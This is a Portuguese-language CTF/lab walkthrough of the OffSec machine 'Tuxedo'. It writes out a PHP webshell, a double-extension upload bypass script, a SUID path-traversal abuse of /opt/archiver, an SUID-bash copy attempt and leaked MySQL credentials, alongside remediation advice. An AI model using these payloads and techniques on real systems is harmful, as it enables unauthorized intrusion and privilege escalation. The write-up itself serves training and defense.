---
tags: [pentest, ctf, writeup, "OffSec-lab", "apache-php-mysql"]
alvo: "192.168.125.188"
hostname: "tuxedo.htb"
plataforma: "OffSec"
servico: "apache/php (upload de arquivo) + mysql + suid custom"
cve: ""
nivel: "Medium"
status: "user-only"
data: "2026-08-14"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Tuxedo (192.168.125.188)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `shell.php.jpg` (webshell enviada via upload), `archiver` (cópia do binário SUID analisado), `nmap_full.txt`, `linux-exploit-suggester_output.txt`.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/SSH, 80/HTTP (Apache 2.4.58, título "Tuxedo")
  → Enum web (whatweb) → e-mail admin@tuxedo.htb revela domínio tuxedo.htb
    → register.php (upload de "logo de time") → bypass de filtro de extensão (dupla extensão .php.jpg)
      → RCE como www-data → leitura de conn.php (credenciais MySQL de "acaard")
        → engenharia reversa de /opt/archiver (SUID root, path traversal em glob())
          → mover /home/acaard/local.txt (644, legível) para /var/log/ → FLAG DE USUÁRIO
            → privesc para root BLOQUEADA (escrita restrita a /var/log raso + /tmp; CAP_FSETID ausente; sem sudo/docker/kernel exploit viável)
```

**Resumo executivo:** a máquina ensina encadeamento de upload inseguro (bypass de extensão dupla) para RCE, seguido de leitura de código-fonte para extrair credenciais de banco, e finalmente engenharia reversa de um binário SUID customizado vulnerável a path traversal — mas com um mecanismo de contenção adicional (aparentemente AppArmor) que impede a escalada completa a root apesar do binário rodar como root.

---

## Como pensar neste alvo

- **Observação inicial:** apenas duas portas abertas (22, 80); o `http-title` "Tuxedo" e o e-mail `admin@tuxedo.htb` no fingerprint do `whatweb` revelaram um domínio virtual não óbvio.
- **Restrição:** superfície de ataque mínima — sem portas extras, sem painel administrativo óbvio.
- **Pergunta ofensiva:** "o formulário de upload de logo do time filtra por extensão real ou só pelo nome do arquivo?"
- **Hipótese:** filtro client-side/nome de arquivo ingênuo → bypass com dupla extensão.
- **Teste → resultado:** `shell.php.jpg` e `shell.php.png` foram aceitos (mensagem "team registered successfully"), enquanto `.phtml`, `.php5`, `.pHp`, `.jpg.php` foram rejeitados — confirma que o filtro é uma checagem ingênua da extensão FINAL (ex.: `strpos($nome, '.jpg')` ou checagem de MIME fraca), não da extensão real de execução.
- **Segunda pergunta ofensiva (privesc):** "por que um binário SUID root criado sob medida (`/opt/archiver`) falha ao escrever fora de `/var/log` e `/tmp`, se o `chown` para `root:root` prova que ele tem privilégio elevado?"
- **Hipótese:** existe uma camada de confinamento adicional (AppArmor) anexada ao binário por caminho, independente da confinação do processo pai (que aparecia como `unconfined`).
- **Teste → resultado:** escrita bem-sucedida SOMENTE em `/var/log/` (nível único) e `/tmp/**`; todas as outras 12+ localizações testadas (`/root`, `/home/*`, `/etc/*`, `/opt`, `/var/backups`, `/usr/local/bin`, `/srv`, `/mnt`, `/media`, `/var/spool`, `/var/tmp`, `/dev/shm`, `/run`, `/var/log/apache2`) falharam de forma consistente — padrão incompatível com DAC puro (já que `/var/log` normalmente NÃO é gravável por `www-data`), confirmando uma política de acesso mandatório específica.

---

## Conceitos para iniciante total

### Bypass de filtro de upload por dupla extensão

- **O que é:** técnica para burlar validações de upload que verificam apenas se o nome do arquivo "contém" ou "termina com" uma extensão permitida (ex.: imagem).
- **Por que o bug existe:** o servidor Apache, quando configurado com `mod_mime`/`AddHandler` de forma frouxa (ou o código PHP faz uma checagem ingênua como `str_contains($nome, '.jpg')`), pode tratar um arquivo `shell.php.jpg` de duas formas problemáticas: (1) a aplicação aceita porque "vê" `.jpg` no nome; (2) dependendo da configuração, o Apache ainda invoca o handler PHP porque o nome contém `.php` em algum ponto do caminho.
- **Efeito prático:** um arquivo com conteúdo PHP malicioso passa pela validação de "é uma imagem" e, ao ser acessado via HTTP, é executado como script PHP pelo servidor.
- **Analogia:** é como um segurança que só olha se o crachá tem a palavra "VISITANTE" escrita em algum lugar — um crachá "VISITANTE-COM-ACESSO-TOTAL" ainda passa.

### Path traversal em `glob()` (C) via validação de prefixo com `strncmp`

- **O que é:** falha onde a validação de que um caminho está dentro de um diretório permitido é feita apenas comparando os primeiros N caracteres da STRING, sem resolver `..` (componentes de diretório pai) antes da comparação.
- **Por que o bug existe:** o binário `/opt/archiver` monta o padrão de busca do `glob()` diretamente a partir do argumento do usuário (`argv[1]`) e depois valida com `strncmp(caminho, "/var/log/", 9) == 0`. Como o kernel resolve `..` durante a chamada de sistema (não a função `strncmp`), uma string como `/var/log/../../root/*` passa na validação (começa com `/var/log/`) mas resolve, na prática, para `/root/*`.
- **Efeito prático:** qualquer caminho do sistema pode ser referenciado como se estivesse "dentro" de `/var/log`, permitindo que um binário SUID pensado apenas para arquivar logs seja usado para listar/mover arquivos de qualquer lugar do disco.
- **Analogia:** é como um porteiro que só verifica se o crachá começa com "Prédio A/" — um crachá "Prédio A/../Prédio B/Cofre" ainda passa, porque ele não caminha o texto até o destino real.

### Capabilities do Linux vs. bit SUID

- **O que é:** o bit SUID faz um processo herdar o UID efetivo do dono do arquivo (aqui, root) ao ser executado. Capabilities são permissões granulares (ex.: `CAP_CHOWN`, `CAP_DAC_OVERRIDE`, `CAP_FSETID`) que decompõem o que "ser root" realmente permite.
- **Por que o bug (parcialmente) não é explorável aqui:** mesmo com UID efetivo 0 confirmado (o `chown()` para `root:root` funciona, o que exige `CAP_CHOWN`), a operação de `rename()` para fora de `/var/log`/`tmp` falhava — sugerindo que `CAP_DAC_OVERRIDE` não estava disponível para essas operações, e que a técnica clássica de preservar o bit SUID via `chown` (que depende de `CAP_FSETID`) também foi bloqueada (o bit SUID foi removido após o chown).
- **Efeito prático:** o binário tem privilégio real, mas artificialmente contido — uma configuração de segurança em camadas (defense in depth) que, neste caso, resistiu à exploração completa dentro do tempo do engajamento.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.125.188` |
| IP do atacante (tun0) | `ip -4 addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `echo "192.168.125.188 tuxedo.htb" \| sudo tee -a /etc/hosts` (revelado via e-mail no fingerprint `whatweb`) |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `objdump`, `strace`, `pspy64`, `linux-exploit-suggester`, `mysql` client |
| Wordlists | não foi necessário fuzzing de diretório — vetor encontrado direto no HTML da página inicial |

> ⚠️ Variáveis (`<IP_ALVO>`, `<IP_TUN0>`) só aparecem no modelo — no corpo abaixo usamos sempre os valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.125.188
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 14.97 seconds
```

**O que observar:** apenas SSH e HTTP — a superfície de ataque está necessariamente na aplicação web (ou em credenciais SSH obtidas indiretamente).

**Decisão tomada:** seguir para etapa 2 com as portas reais (22, 80).

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.125.188.txt 192.168.125.188
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b5:21:e7:71:bb:3d:e0:d3:e9:d8:64:27:a5:f0:4a:d8 (ECDSA)
|_  256 51:a0:b1:0f:18:9d:e9:c7:6b:5d:f4:13:66:5b:55:be (ED25519)
80/tcp open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Tuxedo
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title` → "Tuxedo" — nome próprio, sugere domínio virtual customizado.
- Nenhum CVE óbvio para OpenSSH 9.6p1 ou Apache 2.4.58 (versões recentes/patcheadas).

**Decisão tomada:** enumerar a aplicação web manualmente antes de qualquer fuzzing de diretório.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar tecnologia/stack e possíveis domínios virtuais escondidos.

**O que fazer:**

```bash
curl -sI http://192.168.125.188 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.125.188
```

| Comando | Objetivo |
|---|---|
| `curl -sI` | Só cabeçalhos (`-s` silencioso, `-I` HEAD) — o servidor se apresenta aqui |
| `\| grep -iE` | Filtra linhas de interesse (`-i` ignora caixa, `-E` regex estendida) |
| `whatweb` | Fingerprint por assinaturas — confirma CMS e tecnologias |

**Saída obtida:**

```
Server: Apache/2.4.58 (Ubuntu)
---
http://192.168.125.188 [200 OK] Apache[2.4.58], Country[RESERVED][ZZ],
Email[admin@tuxedo.htb], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.58 (Ubuntu)],
IP[192.168.125.188], JQuery, Script, Title[Tuxedo]
```

**O que observar:** o campo `Email[admin@tuxedo.htb]` revelou o domínio `tuxedo.htb`, não anunciado em nenhum outro lugar até então.

**Decisão tomada:** adicionar `tuxedo.htb` a `/etc/hosts` e navegar pelo site nesse domínio.

```bash
echo "192.168.125.188 tuxedo.htb" | sudo tee -a /etc/hosts
curl -s http://tuxedo.htb -o /tmp/tuxedo_index.html
grep -iE "href=|src=" /tmp/tuxedo_index.html
```

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://tuxedo.htb/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:** nenhum arquivo sensível padrão exposto (todos retornaram 404).

**Decisão: rodar feroxbuster/gobuster?**

> Não foi necessário — o próprio HTML da página inicial revelou o vetor: um link `register.php` ("Register here!") com um formulário de "Registro de time de CTF" contendo campo de upload `teamLogo` (`multipart/form-data`). Como CMS/superfície já ficaram claros, pulei direto para a exploração desse formulário em vez de rodar fuzzing de diretório.

Mais adiante, já com shell, rodei um `gobuster vhost` para checar domínios adicionais (resultado negativo):

```bash
gobuster vhost -u http://tuxedo.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -t 50
```

**Saída obtida:** nenhum vhost adicional encontrado.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** o formulário de upload (`register.php`) valida o tipo de arquivo de forma insuficiente?

```bash
curl -s http://tuxedo.htb/register.php -o /tmp/register.html
cat /tmp/register.html
```

**O que observar:** formulário POST para `register.php` com campos `teamName`, `teamMembers`, `leaderEmail`, `teamLogo` (`type="file"`, obrigatório) — clássico ponto de upload sem validação server-side visível no HTML.

### Confirmar que o vetor existe no alvo

```bash
cat > /tmp/shell.php << 'EOF'
<?php system($_GET['cmd']); ?>
EOF
curl -s -F "teamName=test" -F "teamMembers=a,b,c" -F "leaderEmail=test@test.com" \
     -F "teamLogo=@/tmp/shell.php;type=image/png" http://tuxedo.htb/register.php
```

**Saída obtida:** `Invalid file type! Upload images only please` — filtro de extensão ativo, confirma que o endpoint processa e valida o upload (vetor existe, precisa de bypass).

### Execução do exploit — bypass de filtro por dupla extensão

```bash
for name in "shell.phtml" "shell.php.jpg" "shell.php5" "shell.pHp" "shell.php.png" "shell.jpg.php"; do
  cp /tmp/shell.php /tmp/$name
  curl -s -c /tmp/c2.txt -b /tmp/c2.txt -F "teamName=t" -F "teamMembers=a,b,c" \
       -F "leaderEmail=t@t.com" -F "teamLogo=@/tmp/$name;type=image/png" \
       http://tuxedo.htb/register.php -o /dev/null
  curl -s -c /tmp/c2.txt -b /tmp/c2.txt http://tuxedo.htb/register.php \
       | grep -oE 'message (error|success)">[^<]*'
done
```

**Explicação do argumento passado:** o nome do arquivo enviado no campo `teamLogo` é a única entrada controlada; o filtro do servidor decide aceitar/rejeitar com base nesse nome, e o Apache decide executar como PHP com base na presença de `.php` em qualquer posição do nome — as duas checagens usam critérios diferentes, e isso é o que o bypass explora.

**Saída obtida:**

```
shell.phtml    => message error">Invalid file type! ...
shell.php.jpg  => message success">team registered successfully!
shell.php5     => message error">Invalid file type! ...
shell.pHp      => message error">Invalid file type! ...
shell.php.png  => message success">team registered successfully!
shell.jpg.php  => message error">Invalid file type! ...
```

**O que observar:** o filtro só barra extensões que NÃO terminam em `.jpg`/`.png` — a checagem olha apenas o SUFIXO do nome, não a extensão de execução real (`.php` no meio do nome passa).

### Localizar o diretório de upload e confirmar RCE

```bash
for d in uploads logos images assets/uploads files team_logos; do
  for ext in php.jpg php.png; do
    CODE=$(curl -so /dev/null -w "%{http_code}" http://tuxedo.htb/$d/shell.$ext)
    [ "$CODE" != "404" ] && echo "$CODE -> /$d/shell.$ext"
  done
done
```

**Saída obtida:** `500 -> /logos/shell.php.jpg` (e `.png`) — o arquivo existe e o Apache tentou processá-lo como PHP (erro 500 porque `$_GET['cmd']` estava vazio).

```bash
curl -s "http://tuxedo.htb/logos/shell.php.jpg?cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Decisão tomada:** RCE confirmado como `www-data`. Webshell final: `http://tuxedo.htb/logos/shell.php.jpg?cmd=<comando>` — usado como canal primário de execução por ser mais estável que reverse shell (ver Troubleshooting).

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```bash
id; hostname; whoami
cat /etc/passwd | grep -v nologin | grep -v false
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
lab-ocr-ubuntu24-tux-242-075
www-data
---
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
acaard:x:1001:1001::/home/acaard:/bin/sh
```

**Busca por credenciais no código-fonte:**

```bash
find /var/www -name '*.php' 2>/dev/null | xargs grep -l 'mysqli\|PDO\|password\|DB_' 2>/dev/null
cat /var/www/tuxedoctfv1/conn.php
```

**Saída obtida:**

```php
$db_server = "localhost";
$db_user = "acaard";
$db_pass = "j4<N},37o9,U/w";
$db_name = "tuxedoctf";
```

**O que observar:** credenciais de banco do usuário `acaard`, que também existe como usuário do sistema — mas o teste de reuso de senha via SSH (`sshpass`) e `su acaard` FALHOU (senha não reutilizada no SO).

**Descoberta do binário SUID customizado:**

```bash
find / -perm -4000 -type f 2>/dev/null
```

**Saída obtida (relevante):**

```
/opt/archiver
```

```bash
cat /opt/note.txt
```

```
Hello Acaard!
This is me Jake, i want to inform you that i have built the archiver utility
we agreed upon so we can use it for backing up anything or even flag
submissions rotation, maybe that will help us catch cheaters, check it out!
```

**Engenharia reversa (`objdump -d -M intel`):** revelou que `archive()` monta `glob(argv[1])` diretamente e valida apenas o prefixo com `strncmp(caminho, "/var/log/", 9)`, sem resolver `..`.

**Exploração do path traversal — extração da flag de usuário:**

```bash
/opt/archiver '/var/log/../../home/acaard/*' /var/log
ls -la /var/log/local.txt
cat /var/log/local.txt
```

**Saída obtida:**

```
Archiving: /var/log/../../home/acaard/local.txt -> /var/log/local.txt
Log archived successfully.
-rw-r--r-- 1 root root 33 Aug 14 22:57 /var/log/local.txt
```

**Flag de usuário:**

```bash
cat /var/log/local.txt
```

```
ea711d3fad582e27bf10270faf4010c0
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Checklist (todos negativos):**

```bash
sudo -n -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.d/
ls -la /var/run/docker.sock
```

**Saída obtida (resumo):**

```
sudo: a password is required
/opt/archiver (único SUID fora do padrão do SO)
/usr/bin/mtr-packet cap_net_raw=ep
/usr/bin/ping cap_net_raw=ep
(crontab: só entradas padrão do sistema — php sessionclean, sysstat, e2scrub)
srw-rw---- 1 root docker /var/run/docker.sock   (www-data não está no grupo docker)
```

**Vetor de privesc tentado:** abuso do `/opt/archiver` (SUID root, path traversal já confirmado na Fase 4) para escrever um binário SUID próprio ou um job de cron malicioso fora de `/var/log`.

**GTFOBins:** não aplicável — nenhum binário padrão com sudo NOPASSWD encontrado.

**Teste 1 — mover arquivo de teste para diretórios privilegiados:**

```bash
for d in /root /home/acaard /home/ubuntu /usr/local/bin /etc/cron.d /var/backups /srv /mnt /media /opt /var/spool /var/tmp /dev/shm /run /var/log/apache2; do
  echo test > /tmp/freshtest/f_$(echo $d | tr '/' '_')
  /opt/archiver "/var/log/../../tmp/freshtest/f_$(echo $d | tr '/' '_')" "$d"
done
```

**Saída obtida:** `An error has occured.` em TODOS os diretórios acima — apenas `/var/log` (nível único) e `/tmp/**` aceitaram a escrita.

**Teste 2 — confirmar que o processo tem privilégio real (isolando `chown` de `rename`):**

```bash
mkdir -p /tmp/freshtest /tmp/freshtest2
echo marker > /tmp/freshtest/marker
/opt/archiver '/var/log/../../tmp/freshtest/marker' /tmp/freshtest2
ls -la /tmp/freshtest2/marker
```

**Saída obtida:**

```
-rw-r--r-- 1 root root 7 ... marker
```

**O que observar:** `chown` para `root:root` só é possível com `CAP_CHOWN` — confirma que o processo realmente eleva privilégio. Ainda assim, a escrita fora de `/var/log`/`tmp` continuou falhando, indicando uma camada extra de contenção (não pura DAC).

**Teste 3 — tentativa clássica de preservar bit SUID via `chown`:**

```bash
cp /bin/bash /var/www/html/logos/rootshell2
chmod 4755 /var/www/html/logos/rootshell2
/opt/archiver '/var/log/../../var/www/html/logos/rootshell2' /var/log
ls -la /var/log/rootshell2
```

**Saída obtida:**

```
-rwxr-xr-x 1 root root 1446024 ... rootshell2
```

**O que observar:** o bit SUID (`s`) foi REMOVIDO durante o `chown` — comportamento padrão do kernel quando `CAP_FSETID` não está disponível para o processo, mesmo com UID efetivo 0. Reforça a hipótese de confinamento adicional (provável AppArmor anexado por caminho ao executável, ativo mesmo com o processo pai relatando `unconfined` em `/proc/self/attr/current`).

**Outras tentativas descartadas:**
- `linux-exploit-suggester` no kernel `6.8.0-87-generic` (Ubuntu 24.04.1, build out/2025): **zero exploits sugeridos**, mesmo os de baixa probabilidade.
- `pspy64` (90s de monitoramento): nenhum processo root fora do cron padrão do sistema.
- `docker.sock`: `root:docker` (0660), `www-data` fora do grupo.
- pkexec/PwnKit: binário não instalado.
- needrestart: versão `3.6-7ubuntu4.5` (patch de segurança já aplicado).
- Container Docker interno "butler" (172.17.0.2, iniciado por `/usr/local/bin/fix-butler.sh` via `systemd`): identificado como um DESAFIO CTF separado dentro da própria plataforma (`challenges.php`), com endpoint de execução de comando protegido por whitelist estrita (`pwd`, `hostname`, `date`, `uptime`, `ps`, `env`, `w`, `who`, `free`, `netstat`, `help`, `clear`, `exit` — sem argumentos, sem encadeamento) — sem bypass encontrado, e sem relação aparente com o host.

**Status:** root **não obtido** dentro do tempo do engajamento. A flag de root foi localizada (`/root/proof.txt`, movida para `/var/log/proof.txt` via o mesmo path traversal), mas seu conteúdo permanece protegido por modo `600 root:root` — o `archiver` nunca lê bytes de arquivo (só `glob`/`rename`/`chown`), então essa permissão nunca é contornada por esse vetor.

```bash
cat /var/log/proof.txt
```

```
cat: /var/log/proof.txt: Permission denied
```

---

## Alternativa visual com Burp Suite

> Preenchido para o passo de bypass de upload — o ponto do engajamento mais didático de reproduzir na interface.

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080` e importar o certificado do Burp.
2. Proxy → Intercept ON → submeter o formulário `register.php` com um arquivo `shell.php` anexado no campo `teamLogo`.
3. Interceptar a requisição `POST /register.php`, localizar o cabeçalho `Content-Disposition: form-data; name="teamLogo"; filename="shell.php"`.
4. Editar o `filename` para `shell.php.jpg` diretamente na requisição interceptada (sem precisar renomear o arquivo local) e clicar em Forward.
5. Enviar a mesma requisição para o Repeater (Ctrl+R) para reenviar variações do nome rapidamente (`.phtml`, `.php5`, `.php.png`, etc.) sem precisar refazer o upload pela UI a cada tentativa.
6. Indicador de sucesso: resposta contém `team registered successfully!` (em vez de `Invalid file type!`).

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -F "teamName=t" -F "teamMembers=a,b,c" -F "leaderEmail=t@t.com" \
     -F "teamLogo=@/tmp/shell.php.jpg;type=image/png" http://tuxedo.htb/register.php
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Upload de `shell.php` puro rejeitado | Filtro de extensão checa sufixo do nome | Renomeado para `shell.php.jpg` — filtro engana, Apache ainda executa como PHP |
| `su acaard` / SSH com senha do MySQL falhou | Credencial de banco não é reutilizada no SO | Abandonado; senha só válida para o MySQL local |
| `strace` no binário SUID mostrava `setuid(0) = -1 EPERM` | O `ptrace` (usado pelo `strace`) faz o kernel **remover** os privilégios de SUID do processo rastreado, por design de segurança | Reconhecido como artefato do `strace`; execuções SEM `strace` foram usadas como fonte da verdade |
| `rename()` do `archiver` falhava em quase todo diretório testado | Camada de contenção (provável AppArmor por caminho) restringindo escrita a `/var/log` raso + `/tmp` | Mapeado o perímetro exato via testes sistemáticos; não foi possível ler o perfil como `www-data` (`aa-status` nega) |
| Bit SUID sumia após `chown(0,0)` em arquivo próprio | `CAP_FSETID` indisponível para o processo (mesma contenção) | Técnica clássica de preservação de SUID via chown descartada como inviável neste alvo |
| Reverse shell via `nc` "morria" entre chamadas do Bash tool | Cada invocação do Bash tool é um processo novo; `&` em subshell não sobrevive entre chamadas | Adotado webshell HTTP direto (`?cmd=`) como canal primário, mais confiável para RCE ponto-a-ponto |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Upload arbitrário em `register.php` | Validação de tipo de arquivo baseada apenas em substring do nome (`.jpg`/`.png` em qualquer posição), sem checar `Content-Type` real (magic bytes) nem extensão final estrita | Validar por assinatura binária (magic bytes) + whitelist de extensão ANCORADA (`preg_match('/\.(jpe?g\|png)$/i')`) + servir uploads de um diretório sem execução de PHP (`php_admin_flag engine off` ou fora do webroot) |
| Credenciais em `conn.php` acessível via LFI/RCE | Segredos hardcoded no código-fonte, sem `.env`/cofre de segredos | Mover credenciais para variáveis de ambiente fora do webroot; restringir leitura do diretório da aplicação |
| Path traversal em `/opt/archiver` (`glob()` + `strncmp` de prefixo) | Validação de caminho feita por comparação de string sem canonicalizar (`realpath()`) antes de checar o prefixo | Usar `realpath()`/`canonicalize_file_name()` no caminho de entrada ANTES de qualquer comparação de prefixo; nunca confiar em `strncmp` sobre entrada não normalizada |

---

## Glossário

- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **SUID** — bit que faz um binário executar com as permissões do dono (aqui, root).
- **Path traversal** — uso de `..` (diretório pai) para escapar de um diretório restrito.
- **`glob()`** — função de biblioteca C que expande padrões de arquivo (curingas) em uma lista de caminhos correspondentes.
- **`strncmp()`** — função C que compara os primeiros N caracteres de duas strings; não resolve caminhos, só compara texto.
- **AppArmor** — módulo de segurança do kernel Linux (LSM) que restringe o que um programa pode fazer (arquivos, capabilities) por meio de um "perfil", independente das permissões DAC tradicionais.
- **Capability (Linux)** — permissão granular que decompõe os privilégios de root (ex.: `CAP_CHOWN`, `CAP_DAC_OVERRIDE`, `CAP_FSETID`) em unidades menores.
- **DAC (Discretionary Access Control)** — o modelo tradicional de permissões Unix (dono/grupo/outros, `rwx`).
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell.
- **Webshell** — script (aqui, PHP) enviado ao servidor que permite executar comandos via requisição HTTP.
- **pspy** — ferramenta que monitora processos em execução sem precisar de privilégios de root, útil para flagrar cron jobs/scripts rodando como root.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Domínio virtual descoberto via fingerprint (e-mail no whatweb)
- [x] Vetor confirmado no alvo (curl) antes de insistir no exploit
- [x] Nomes reais dos campos de formulário inspecionados no HTML
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + `/etc/crontab` checados
- [x] Flag de usuário localizada por `find`/traversal, conteúdo lido (não confiado no nome)
- [ ] Flag de root — **localizada mas conteúdo não acessível** (modo `600`, sem primitivo de leitura no binário SUID)
- [x] Artefatos criados salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap -p- → 22,80
  → whatweb → e-mail admin@tuxedo.htb revela vhost tuxedo.htb
    → register.php (upload) → bypass extensão dupla (shell.php.jpg)
      → RCE www-data → conn.php → credenciais MySQL (acaard, não reutilizadas no SO)
        → find SUID → /opt/archiver → objdump → path traversal em glob()+strncmp
          → mover /home/acaard/local.txt → /var/log/ → FLAG USUÁRIO
            → tentativas de escrita fora de /var/log,/tmp → bloqueadas (contenção tipo AppArmor)
              → sudo/docker/kernel/needrestart/pkexec → sem vetor
                → ROOT NÃO OBTIDO (flag localizada, conteúdo protegido por modo 600)
```
